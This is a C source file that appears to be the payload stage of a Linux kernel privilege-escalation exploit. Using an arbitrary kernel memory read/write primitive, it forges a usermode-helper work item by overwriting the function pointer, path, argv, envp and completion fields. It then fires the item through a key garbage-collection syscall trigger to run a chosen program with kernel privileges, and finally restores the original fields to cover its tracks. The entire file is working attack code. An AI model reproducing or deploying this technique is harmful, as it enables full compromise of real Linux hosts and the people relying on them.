#define _DEFAULT_SOURCE 1
/* SPDX-License-Identifier: Apache-2.0 */
#include "support/umh_core.h"

#include <unistd.h>

#include <stddef.h>
#include <sys/syscall.h>

int umh_core_write64_verified(const struct umh_core_io *io, uint64_t addr,
                              uint64_t value)
{
    uint64_t got = 0;

    if (!io || !io->write64 || !io->read64) return -1;
    if (io->write64(io->ctx, addr, value) != 0) return -1;
    if (io->read64(io->ctx, addr, &got) != 0) return -1;
    return got == value ? 0 : -1;
}

int umh_core_write_cstr(const struct umh_core_io *io, uint64_t dst,
                        const char *s)
{
    const unsigned char *p = (const unsigned char *)(s ? s : "");

    for (;;)
    {
        uint64_t word = 0;
        int term = 0;
        for (size_t i = 0; i < 8; i++)
        {
            unsigned char c = 0;
            if (!term)
            {
                c = *p++;
                if (c == 0) term = 1;
            }
            word |= (uint64_t)c << (unsigned)(8 * i);
        }
        if (umh_core_write64_verified(io, dst, word) != 0) return -1;
        dst += 8;
        if (term) return 0;
    }
}

static uint32_t field_offset_pre(const struct umh_core_facts *f, int field)
{
    switch (field)
    {
    case UMH_FIELD_FUNC: return f->work_func;
    case UMH_FIELD_COMPLETE: return f->sub_complete;
    case UMH_FIELD_PATH: return f->sub_path;
    case UMH_FIELD_ARGV: return f->sub_argv;
    case UMH_FIELD_ENVP: return f->sub_envp;
    case UMH_FIELD_WAIT: return f->sub_wait;
    case UMH_FIELD_INIT: return f->sub_init;
    case UMH_FIELD_CLEANUP: return f->sub_cleanup;
    default: return 0;
    }
}

/* Refuses a host whose profile says any overwritten field is not restorable. */
int umh_core_host_restorable(const struct umh_core_facts *f)
{
    int i;

    if (!f || !f->host.restorable) return 0;
    for (i = 0; i < UMH_FIELD_COUNT; i++)
        if (!f->host.has[i]) return 0;
    return 1;
}

int umh_core_queue(const struct umh_core_io *io, struct umh_core_facts *f,
                   uint64_t text_base, uint64_t path, uint64_t arg0,
                   uint64_t arg1, uint64_t arg2, uint64_t argv_alias,
                   uint64_t comp_alias, uint64_t envp_alias)
{
    uint64_t host, list, vals[UMH_FIELD_COUNT];
    int i;

    if (!io || !f || !io->write64 || !io->read64) return -2;
    f->host.queued = 0;
    f->host.live_originals = 0;
    if (!umh_core_host_restorable(f)) return -2;

    /* Capture the LIVE original qwords before writing anything. A failed read
     * refuses the patch up front and never touches host state. */
    host = text_base + f->host.symbol;
    for (i = 0; i < UMH_FIELD_COUNT; i++)
    {
        uint64_t v = 0;
        if (io->read64(io->ctx, host + field_offset_pre(f, i), &v) != 0)
            return -2;
        vals[i] = v;
    }
    for (i = 0; i < UMH_FIELD_COUNT; i++)
    {
        f->host.original[i] = vals[i];
        f->host.has[i] = 1;
    }
    f->host.live_originals = 1;

    /* argv array (always NULL-terminated at slot 3) and forged completion. */
    if (umh_core_write64_verified(io, argv_alias, arg0) != 0) return -1;
    if (umh_core_write64_verified(io, argv_alias + 8, arg1) != 0) return -1;
    if (umh_core_write64_verified(io, argv_alias + 16, arg2) != 0) return -1;
    if (umh_core_write64_verified(io, argv_alias + 24, 0) != 0) return -1;
    list = comp_alias + f->comp_task_list;
    if (umh_core_write64_verified(io, list, list) != 0) return -1;
    if (umh_core_write64_verified(io, list + 8, list) != 0) return -1;
    /* Host fields from here on: mark queued before the first host write so a
     * mid-sequence failure is still restored on the way out. */
    f->host.queued = 1;
    if (umh_core_write64_verified(io, host + f->sub_envp, envp_alias) != 0) return -1;
    if (umh_core_write64_verified(io, host + f->sub_wait, 0) != 0) return -1;
    if (umh_core_write64_verified(io, host + f->sub_init, 0) != 0) return -1;
    if (umh_core_write64_verified(io, host + f->sub_cleanup, 0) != 0) return -1;
    if (umh_core_write64_verified(io, host + f->sub_complete, comp_alias) != 0) return -1;
    if (umh_core_write64_verified(io, host + f->sub_path, path) != 0) return -1;
    if (umh_core_write64_verified(io, host + f->sub_argv, argv_alias) != 0) return -1;
    if (umh_core_write64_verified(io, host + f->work_func, text_base + f->exec_work) != 0) return -1;
    return 0;
}

static int restore_fields(const struct umh_core_io *io, struct umh_core_facts *f,
                          uint64_t text_base)
{
    uint64_t host;
    int ok = 1;
    const int order[UMH_FIELD_COUNT] = {
        UMH_FIELD_FUNC, UMH_FIELD_COMPLETE, UMH_FIELD_PATH, UMH_FIELD_ARGV,
        UMH_FIELD_ENVP, UMH_FIELD_WAIT, UMH_FIELD_INIT, UMH_FIELD_CLEANUP,
    };

    if (!f->host.queued) return 0;
    host = text_base + f->host.symbol;
    /* Never short-circuit: attempt every field even on failure. work.func
     * first so external re-queueing is closed in one write. */
    for (int k = 0; k < UMH_FIELD_COUNT; k++)
    {
        const int i = order[k];
        const uint64_t value = f->host.live_originals
                                   ? f->host.original[i]
                                   : (f->host.original[i] == 0 ? 0
                                                               : text_base + f->host.original[i]);
        if (umh_core_write64_verified(io, host + field_offset_pre(f, i), value) != 0)
            ok = 0;
    }
    if (ok) f->host.queued = 0;
    return ok ? 0 : -1;
}

int umh_core_restore_ex(const struct umh_core_io *io, struct umh_core_facts *f,
                        uint64_t text_base, int *barrier_seen)
{
    uint64_t host;

    if (barrier_seen) *barrier_seen = 0;
    if (!io || !f || !io->write64 || !io->read64) return -1;
    if (!f->host.queued) return 0;
    host = text_base + f->host.symbol;
    /* Kernel-thread completion barrier: call_usermodehelper_exec_async writes
     * sub_info->retval and then umh_complete does xchg(&complete, NULL) BEFORE
     * returning into userspace (or before do_exit on failure). Observing the
     * forged complete pointer replaced by 0 proves the kernel has made its LAST
     * write to every borrowed sub_info slot. */
    for (int w = 0; w < 400; w++)
    {
        uint64_t cur = 1;
        if (io->read64(io->ctx, host + f->sub_complete, &cur) == 0 && cur == 0)
        {
            if (barrier_seen) *barrier_seen = 1;
            usleep(1000);
            break;
        }
        usleep(10000);
    }
    return restore_fields(io, f, text_base);
}

int umh_core_restore(const struct umh_core_io *io, struct umh_core_facts *f,
                     uint64_t text_base)
{
    return umh_core_restore_ex(io, f, text_base, NULL);
}

int umh_core_trigger_key_gc(void)
{
    long key = syscall(SYS_add_key, "user", "ghostlock", "x", 1,
                       -2 /* KEY_SPEC_PROCESS_KEYRING */);
    long rc;

    if (key < 0) return 0;
    rc = syscall(SYS_keyctl, 9 /* KEYCTL_UNLINK */, key,
                 -2 /* KEY_SPEC_PROCESS_KEYRING */, 0, 0);
    return rc == 0;
}

static int default_trigger(void *ctx)
{
    (void)ctx;
    return umh_core_trigger_key_gc();
}

int umh_core_execute(const struct umh_core_io *io, struct umh_core_facts *f,
                     const struct umh_core_params *p)
{
    int qrc, rrc, bseen = 0;
    int (*trig)(void *ctx);
    void *tctx;

    if (!p || !f || !io) return UMH_CORE_REFUSED;
    qrc = umh_core_queue(io, f, p->text_base, p->path, p->arg0, p->arg1, p->arg2,
                         p->argv_alias, p->comp_alias, p->envp_alias);
    if (qrc == -2) return UMH_CORE_REFUSED;
    if (qrc != 0)
    {
        /* Pre-trigger failure: kernel never ran, so no completion xchg is
         * coming — restore fields immediately without a barrier wait. */
        rrc = restore_fields(io, f, p->text_base);
        return rrc != 0 ? UMH_CORE_RESTORE_DIRTY : UMH_CORE_PATCH_FAILED;
    }

    trig = p->trigger ? p->trigger : default_trigger;
    tctx = p->trigger_ctx ? p->trigger_ctx : NULL;
    if (!trig(tctx))
    {
        rrc = restore_fields(io, f, p->text_base);
        return rrc != 0 ? UMH_CORE_RESTORE_DIRTY : UMH_CORE_TRIGGER_FAILED;
    }

    rrc = umh_core_restore_ex(io, f, p->text_base, &bseen);
    if (rrc != 0) return UMH_CORE_RESTORE_DIRTY;
    return bseen ? UMH_CORE_OK : UMH_CORE_BARRIER_TIMEOUT;
}
